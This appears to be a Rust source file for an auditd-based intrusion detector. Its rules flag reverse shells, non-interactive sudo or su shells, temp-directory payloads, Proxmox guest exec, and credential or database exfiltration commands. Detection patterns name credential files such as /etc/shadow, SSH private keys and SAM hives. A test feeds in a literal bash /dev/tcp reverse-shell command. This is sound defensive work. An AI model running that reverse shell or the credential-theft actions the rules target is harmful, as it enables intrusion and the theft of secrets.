use crate::detectors::command_profile::assess_network_execution_command;
use crate::detectors::process_rules::{interpreter_suspicious_script_path, path_in_suspicious_dirs};
use crate::detectors::{evidence, string_field, DetectContext, Detector};
use crate::rules::model::RuleMetadata;
use sentinel_core::{Category, Evidence, Finding, RawEvent, Severity};

pub struct AuditDetector;

impl Detector for AuditDetector {
    fn name(&self) -> &'static str {
        "audit_rules"
    }

    fn rules(&self) -> Vec<RuleMetadata> {
        vec![
            RuleMetadata::new(
                "AUDIT-001",
                "Audit log captured network command execution",
                Category::Process,
                Severity::High,
                "auditd captured a short-lived command that bridges network activity into command execution.",
            ),
            RuleMetadata::new(
                "AUDIT-002",
                "Audit log captured non-interactive privilege execution",
                Category::Privilege,
                Severity::Medium,
                "auditd captured sudo, su, or pkexec launching a non-interactive command shell.",
            ),
            RuleMetadata::new(
                "AUDIT-003",
                "Audit log captured suspicious temporary script or credential/database exfiltration",
                Category::Process,
                Severity::High,
                "auditd captured a short-lived temporary binary/script execution, bulk database dump, or credential archive command.",
            ),
        ]
    }

    fn detect(&self, events: &[RawEvent], ctx: &DetectContext) -> Vec<Finding> {
        if !ctx.config.advanced_collectors.auditd_enabled {
            return Vec::new();
        }
        let mut findings = Vec::new();
        for event in events.iter().filter(|event| event.kind == "audit_exec") {
            if let Some(finding) = audit_network_execution(event, ctx) {
                findings.push(finding);
            }
            if let Some(finding) = audit_privilege_execution(event, ctx) {
                findings.push(finding);
            }
            if let Some(finding) = audit_suspicious_temp_or_exfil(event, ctx) {
                findings.push(finding);
            }
        }
        findings
    }
}

fn audit_network_execution(event: &RawEvent, ctx: &DetectContext) -> Option<Finding> {
    let argv = audit_command(event);
    let assessment = assess_network_execution_command(&argv);
    if !assessment.is_suspicious() {
        return None;
    }
    Some(
        Finding::new(
            &ctx.host_id,
            "Audit log captured network command execution",
            "A short-lived command captured by auditd appears to bridge network activity into command execution.",
            Severity::High,
            Category::Process,
            "AUDIT-001",
            audit_subject(event, &argv),
        )
        .with_evidence(audit_common_evidence(event, &argv, vec![
            evidence("command_features", assessment.feature_names()),
            evidence("risk_reason", assessment.reason_text()),
            evidence("risk_score", assessment.score.to_string()),
        ]))
        .with_impact(vec![
            "Short-lived network execution commands may finish before procfs polling can observe them.".to_string(),
        ])
        .with_recommendations(vec![
            "Review surrounding audit records with the same msg/session id and inspect persistence locations.".to_string(),
            "If this was not an administrative action, preserve audit logs before cleanup.".to_string(),
        ]),
    )
}

fn audit_privilege_execution(event: &RawEvent, ctx: &DetectContext) -> Option<Finding> {
    let argv = audit_command(event);
    let stdin_password = is_sudo_stdin_password(&argv);
    if !stdin_password && !privilege_command_with_noninteractive_shell(&argv) {
        return None;
    }
    let (severity, reason, feature, score) = if stdin_password {
        (
            Severity::High,
            "sudo received password via stdin (-S / --stdin), commonly used in scripted password-reuse privilege escalation",
            "sudo_stdin_password",
            80,
        )
    } else {
        (
            Severity::Medium,
            "privilege utility launched a command shell",
            "privilege_noninteractive_shell",
            65,
        )
    };
    Some(
        Finding::new(
            &ctx.host_id,
            "Audit log captured non-interactive privilege execution",
            "sudo, su, or pkexec executed a non-interactive privilege escalation command from audit logs.",
            severity,
            Category::Privilege,
            "AUDIT-002",
            audit_subject(event, &argv),
        )
        .with_evidence(audit_common_evidence(event, &argv, vec![
            evidence("privilege_tool", privilege_tool(&argv).unwrap_or("unknown")),
            evidence("risk_features", feature),
            evidence("risk_reason", reason),
            evidence("risk_score", score.to_string()),
        ]))
        .with_impact(vec![
            "Non-interactive privileged commands are common in automation but can also indicate post-login execution or scripted password-reuse privilege escalation.".to_string(),
        ])
        .with_recommendations(vec![
            "Confirm the session, parent process, and operator identity around this audit record.".to_string(),
        ]),
    )
}

#[derive(Debug, Clone, Copy)]
pub(crate) struct PostExploitCommandSignal {
    pub feature: &'static str,
    pub reason: &'static str,
    pub score: u16,
    pub critical: bool,
}

/// Shared high-confidence classifier for post-exploitation, virtualization abuse,
/// offline credential/database extraction, and loot archiving commands.
pub(crate) fn classify_post_exploit_command(argv: &str) -> Option<PostExploitCommandSignal> {
    if looks_like_pve_guest_exec(argv) {
        return Some(PostExploitCommandSignal {
            feature: "pve_guest_exec",
            reason: "Proxmox VE host invoked qm guest exec / pct exec to run commands inside a guest VM/container",
            score: 95,
            critical: true,
        });
    }
    if looks_like_vm_disk_snapshot_exfil(argv) {
        return Some(PostExploitCommandSignal {
            feature: "vm_disk_snapshot_exfil",
            reason: "host created or mapped a VM disk LVM snapshot / partition device for offline disk extraction",
            score: 88,
            critical: false,
        });
    }
    if looks_like_offline_credential_read(argv) {
        return Some(PostExploitCommandSignal {
            feature: "offline_credential_read",
            reason: "command extracts hashes, private keys, or database credentials directly from disk files or containers",
            score: 85,
            critical: false,
        });
    }
    if looks_like_sensitive_credential_archive(argv) {
        return Some(PostExploitCommandSignal {
            feature: "audit_credential_archive",
            reason: "command archives sensitive SSH keys, password vaults, databases, or loot bundles",
            score: 85,
            critical: false,
        });
    }
    if looks_like_bulk_db_dump(argv) {
        return Some(PostExploitCommandSignal {
            feature: "audit_bulk_db_dump",
            reason: "command performs bulk database schema/table dumping or file export",
            score: 75,
            critical: false,
        });
    }
    None
}

fn audit_suspicious_temp_or_exfil(event: &RawEvent, ctx: &DetectContext) -> Option<Finding> {
    let argv = audit_command(event);
    let exe = string_field(event, "exe");
    let comm = string_field(event, "comm");

    let mut reasons = Vec::new();
    let mut features = Vec::new();
    let mut score: u16 = 0;
    let mut critical = false;

    let exe_in_temp = is_ephemeral_temp_path(&exe)
        || (!exe.starts_with("/run/")
            && path_in_suspicious_dirs(&exe, &ctx.config.process.suspicious_dirs));
    if exe_in_temp {
        score = score.max(85);
        reasons.push("short-lived binary executed directly from a temporary staging directory");
        features.push("audit_temp_executable");
    }

    if let Some(script_path) =
        interpreter_suspicious_script_path(&exe, &comm, &argv, &ctx.config.process.suspicious_dirs)
    {
        score = score.max(80);
        reasons.push("short-lived interpreter executed a script under a temporary staging directory");
        features.push("audit_temp_script");
        let _ = script_path;
    }

    if let Some(sig) = classify_post_exploit_command(&argv) {
        score = score.max(sig.score);
        reasons.push(sig.reason);
        features.push(sig.feature);
        if sig.critical {
            critical = true;
        }
    }

    if score < 70 {
        return None;
    }

    let severity = if critical {
        Severity::Critical
    } else {
        Severity::High
    };

    Some(
        Finding::new(
            &ctx.host_id,
            "Audit log captured suspicious temporary script or exfiltration command",
            "auditd captured a short-lived temporary payload execution, virtualization abuse, offline credential read, bulk database dump, or credential archive command.",
            severity,
            Category::Process,
            "AUDIT-003",
            audit_subject(event, &argv),
        )
        .with_evidence(audit_common_evidence(
            event,
            &argv,
            vec![
                evidence("risk_features", features.join(", ")),
                evidence("risk_reason", reasons.join("; ")),
                evidence("risk_score", score.to_string()),
            ],
        ))
        .with_impact(vec![
            "Short-lived staging scripts, virtualization guest execution, disk snapshot mounting, bulk database exports, or credential archiving strongly indicate active post-compromise theft.".to_string(),
        ])
        .with_recommendations(vec![
            "Inspect surrounding audit records for the same session/uid and verify whether the command was authorized maintenance.".to_string(),
            "Preserve audit logs and inspect /tmp, /var/tmp, PVE snapshots, and outbound network history if unauthorized.".to_string(),
        ]),
    )
}

fn is_ephemeral_temp_path(path: &str) -> bool {
    let norm = path.trim().replace('\\', "/").to_ascii_lowercase();
    norm.starts_with("/tmp/")
        || norm.starts_with("/var/tmp/")
        || norm.starts_with("/dev/shm/")
}

fn looks_like_pve_guest_exec(argv: &str) -> bool {
    let tokens: Vec<String> = argv
        .split_whitespace()
        .map(|t| t.to_ascii_lowercase())
        .collect();
    let first = token_basename(tokens.first().map(String::as_str).unwrap_or(""));
    if first == "qm" {
        return tokens.get(1).map(String::as_str) == Some("guest")
            && tokens.get(2).map(String::as_str) == Some("exec");
    }
    if first == "pct" {
        let is_exec = tokens.get(1).map(String::as_str) == Some("exec");
        let lower = argv.to_ascii_lowercase();
        return is_exec
            && ["/etc/shadow", "default.db", "/root/.ssh", "authorized_keys"]
                .iter()
                .any(|m| lower.contains(m));
    }
    false
}

fn looks_like_vm_disk_snapshot_exfil(argv: &str) -> bool {
    let lower = argv.to_ascii_lowercase();
    if lower.contains("vzdump") || lower.contains("vzsnap-") {
        return false;
    }
    let tokens: Vec<&str> = lower.split_whitespace().collect();
    let first = token_basename(tokens.first().copied().unwrap_or(""));
    match first.as_str() {
        "lvcreate" => {
            let is_snap = tokens
                .iter()
                .any(|t| *t == "-s" || *t == "--snapshot" || (t.starts_with('-') && !t.starts_with("--") && t.contains('s') && !t.contains("size")));
            let targets_vm = lower.contains("vm-") || lower.contains("-disk-");
            let has_offline_mount_flags = tokens.iter().any(|t| {
                *t == "-pr"
                    || *t == "-ky"
                    || *t == "--permission=r"
                    || *t == "--ignoreactivationskip"
            });
            is_snap && targets_vm && has_offline_mount_flags
        }
        "kpartx" => tokens
            .iter()
            .any(|t| *t == "-a" || *t == "-av" || *t == "-va" || *t == "--add"),
        "losetup" => {
            lower.contains("vm-")
                || lower.contains(".qcow2")
                || lower.contains(".raw")
                || lower.contains("-disk-")
        }
        _ => false,
    }
}

fn looks_like_offline_credential_read(argv: &str) -> bool {
    let lower = argv.to_ascii_lowercase();
    let tokens: Vec<&str> = lower.split_whitespace().collect();
    let first = token_basename(tokens.first().copied().unwrap_or(""));
    if matches!(first.as_str(), "strings" | "grep" | "egrep" | "rg" | "hexdump" | "xxd") {
        return [
            ".ibd",
            ".myd",
            "global_priv",
            "default.db",
            "system32/config",
            "/config/sam",
            "/config/security",
            "/etc/shadow",
        ]
        .iter()
        .any(|m| lower.contains(m));
    }
    if matches!(first.as_str(), "cat" | "base64" | "head" | "tail" | "scp" | "cp") {
        // Ignore Debian's routine daily backup (`cp -p /etc/shadow /var/backups/shadow.bak`)
        if first == "cp" && lower.contains("/var/backups/") {
            return false;
        }
        let reads_private_ssh_key = tokens.iter().skip(1).any(|tok| {
            let t = tok.trim_matches(|c| c == '"' || c == '\'');
            !t.ends_with(".pub")
                && (t.contains("/root/.ssh/id_")
                    || t.contains("/.ssh/id_rsa")
                    || t.contains("/.ssh/id_ed25519")
                    || t.contains("/.ssh/id_ecdsa"))
        });
        let base64_private_key = first == "base64"
            && tokens.iter().skip(1).any(|tok| {
                let t = tok.trim_matches(|c| c == '"' || c == '\'');
                !t.ends_with(".pub")
                    && !t.ends_with("fullchain.pem")
                    && !t.ends_with("cert.pem")
                    && !t.ends_with("chain.pem")
                    && !t.ends_with("ca.pem")
                    && (t.ends_with(".pem") || t.ends_with(".key") || t.ends_with(".ppk"))
            });
        return lower.contains("/etc/shadow")
            || reads_private_ssh_key
            || lower.contains("system32/config/sam")
            || base64_private_key;
    }
    if first == "docker" && tokens.get(1).copied() == Some("exec") {
        return [
            "default.db",
            "panel/data",
            "/etc/shadow",
            "user.ibd",
            "credentials.db",
            "repository.conf",
        ]
        .iter()
        .any(|m| lower.contains(m));
    }
    false
}

fn looks_like_bulk_db_dump(argv: &str) -> bool {
    let raw_tokens: Vec<&str> = argv.split_whitespace().collect();
    let lower = argv.to_ascii_lowercase();
    let tokens: Vec<&str> = lower.split_whitespace().collect();
    let first = token_basename(tokens.first().copied().unwrap_or(""));
    if matches!(first.as_str(), "mysqldump" | "mariadb-dump" | "pg_dumpall") {
        let dumps_all = tokens.contains(&"--all-databases") || raw_tokens.contains(&"-A");
        let writes_temp = lower.contains("/tmp/")
            || lower.contains("/var/tmp/")
            || lower.contains("/dev/shm/");
        return writes_temp || dumps_all;
    }
    if matches!(first.as_str(), "mysql" | "mariadb") {
        return lower.contains("information_schema.tables")
            || lower.contains("into outfile")
            || lower.contains("into dumpfile");
    }
    false
}

fn looks_like_sensitive_credential_archive(argv: &str) -> bool {
    let lower = argv.to_ascii_lowercase();
    let tokens: Vec<&str> = lower.split_whitespace().collect();
    let first = token_basename(tokens.first().copied().unwrap_or(""));
    if !matches!(first.as_str(), "tar" | "zip" | "7z" | "7za" | "gzip" | "rclone") {
        return false;
    }
    // Ignore --exclude patterns (e.g. `tar --exclude='*secrets*' ...`) so backup exclusions never alert
    let mut non_exclude_tokens = Vec::new();
    let mut skip_next = false;
    for tok in tokens.iter().skip(1) {
        if skip_next {
            skip_next = false;
            continue;
        }
        if *tok == "--exclude" || *tok == "-x" {
            skip_next = true;
            continue;
        }
        if tok.starts_with("--exclude=") {
            continue;
        }
        non_exclude_tokens.push(*tok);
    }
    let has_sensitive_target = non_exclude_tokens.iter().any(|tok| {
        let t = tok.trim_matches(|c| c == '"' || c == '\'');
        if t.ends_with("fullchain.pem")
            || t.ends_with("cert.pem")
            || t.ends_with("chain.pem")
            || t.ends_with("ca.pem")
        {
            return false;
        }
        [
            "/.ssh",
            "authorized_keys",
            "/etc/shadow",
            "vaultwarden",
            "bitwarden",
            "rclone.conf",
            "db.sqlite3",
            "credentials.db",
            "repository.conf",
            ".ppk",
            ".pem",
            ".kdbx",
            "default.db",
            "system32/config",
            "_hives.tgz",
            "secrets",
        ]
        .iter()
        .any(|marker| t.contains(marker))
    });
    let has_loot_archive_name = non_exclude_tokens.iter().any(|tok| {
        let base = tok.rsplit('/').next().unwrap_or(tok);
        base.starts_with("loot")
            && (base.ends_with(".tgz")
                || base.ends_with(".tar.gz")
                || base.ends_with(".tar")
                || base.ends_with(".zip"))
    });
    has_sensitive_target || has_loot_archive_name
}

fn audit_common_evidence(event: &RawEvent, argv: &str, mut extra: Vec<Evidence>) -> Vec<Evidence> {
    let mut items = vec![
        evidence("argv", argv),
        evidence("exe_path", string_field(event, "exe")),
        evidence("process_name", string_field(event, "comm")),
    ];
    for key in [
        "pid",
        "ppid",
        "uid",
        "auid",
        "ses",
        "msg",
        "terminal",
        "ephemeral_event",
        "event_source_detail",
    ] {
        if let Some(value) = event.field(key).filter(|value| !value.trim().is_empty()) {
            items.push(evidence(key, value));
        }
    }
    items.append(&mut extra);
    items
}

fn audit_command(event: &RawEvent) -> String {
    event
        .field("argv")
        .filter(|value| !value.trim().is_empty())
        .map(str::to_string)
        .or_else(|| event.field("comm").map(str::to_string))
        .unwrap_or_default()
}

fn audit_subject<'a>(event: &'a RawEvent, argv: &'a str) -> &'a str {
    event
        .field("exe")
        .or_else(|| event.field("comm"))
        .filter(|value| !value.trim().is_empty())
        .unwrap_or(argv)
}

fn is_sudo_stdin_password(argv: &str) -> bool {
    let tokens = argv.split_whitespace().collect::<Vec<_>>();
    if privilege_tool_from_tokens(&tokens) != Some("sudo") {
        return false;
    }
    // Only inspect sudo's own leading options BEFORE the executed target command or `--`,
    // so routine commands like `sudo iptables -S`, `sudo dpkg -S foo`, or `sudo curl -fsSL` never false-positive.
    let mut i = 1;
    while i < tokens.len() {
        let token = tokens[i];
        if token == "--" || !token.starts_with('-') || token == "-" {
            break;
        }
        if token == "-S" || token == "--stdin" {
            return true;
        }
        if !token.starts_with("--") && token[1..].contains('S') {
            return true;
        }
        // Skip argument value for sudo options that take a separate parameter
        if matches!(
            token,
            "-u" | "-g"
                | "-p"
                | "-C"
                | "-h"
                | "-t"
                | "-r"
                | "-U"
                | "-D"
                | "-R"
                | "-T"
                | "--user"
                | "--group"
                | "--prompt"
                | "--close-from"
                | "--host"
                | "--type"
                | "--role"
                | "--other-user"
                | "--chdir"
                | "--chroot"
                | "--command-timeout"
        ) {
            i += 2;
            continue;
        }
        i += 1;
    }
    false
}

fn privilege_command_with_noninteractive_shell(argv: &str) -> bool {
    let tokens = argv.split_whitespace().collect::<Vec<_>>();
    let Some(tool) = privilege_tool_from_tokens(&tokens) else {
        return false;
    };
    let has_command_option = tokens.iter().any(|token| {
        matches!(
            token.to_ascii_lowercase().as_str(),
            "-c" | "--command" | "-lc" | "-ic"
        )
    });
    if tool == "su" && has_command_option {
        return true;
    }
    has_command_option && tokens.iter().any(|token| shell_token(token))
}

fn privilege_tool(argv: &str) -> Option<&'static str> {
    let tokens = argv.split_whitespace().collect::<Vec<_>>();
    privilege_tool_from_tokens(&tokens)
}

fn privilege_tool_from_tokens(tokens: &[&str]) -> Option<&'static str> {
    let first = token_basename(tokens.first().copied().unwrap_or(""));
    match first.as_str() {
        "sudo" => Some("sudo"),
        "su" => Some("su"),
        "pkexec" => Some("pkexec"),
        _ => None,
    }
}

fn shell_token(token: &str) -> bool {
    matches!(
        token_basename(token).as_str(),
        "sh" | "bash" | "dash" | "zsh" | "ksh" | "busybox"
    )
}

fn token_basename(token: &str) -> String {
    token
        .trim_matches('"')
        .trim_matches('\'')
        .rsplit('/')
        .next()
        .unwrap_or("")
        .to_ascii_lowercase()
}

#[cfg(test)]
mod tests {
    use super::AuditDetector;
    use crate::detectors::{DetectContext, Detector};
    use sentinel_core::{RawEvent, SentinelConfig};
    use std::sync::Arc;

    #[test]
    fn detects_audit_network_execution_bridge() {
        let ctx = DetectContext::new(Arc::new(SentinelConfig::default()));
        let event = RawEvent::new("auditd", "audit_exec")
            .with_field("argv", "bash -c bash -i >& /dev/tcp/198.51.100.1/4444 0>&1")
            .with_field("exe", "/usr/bin/bash")
            .with_field("comm", "bash");

        let findings = AuditDetector.detect(&[event], &ctx);

        assert!(findings
            .iter()
            .any(|finding| finding.rule_id == "AUDIT-001"));
    }

    #[test]
    fn detects_noninteractive_privilege_execution() {
        let ctx = DetectContext::new(Arc::new(SentinelConfig::default()));
        let event = RawEvent::new("auditd", "audit_exec")
            .with_field("argv", "sudo sh -c id")
            .with_field("exe", "/usr/bin/sudo")
            .with_field("comm", "sudo");

        let findings = AuditDetector.detect(&[event], &ctx);

        assert!(findings
            .iter()
            .any(|finding| finding.rule_id == "AUDIT-002"));
    }

    #[test]
    fn ignores_plain_admin_command() {
        let ctx = DetectContext::new(Arc::new(SentinelConfig::default()));
        let event = RawEvent::new("auditd", "audit_exec")
            .with_field("argv", "sudo systemctl status nginx")
            .with_field("exe", "/usr/bin/sudo")
            .with_field("comm", "sudo");

        let findings = AuditDetector.detect(&[event], &ctx);

        assert!(findings.is_empty());
    }
}
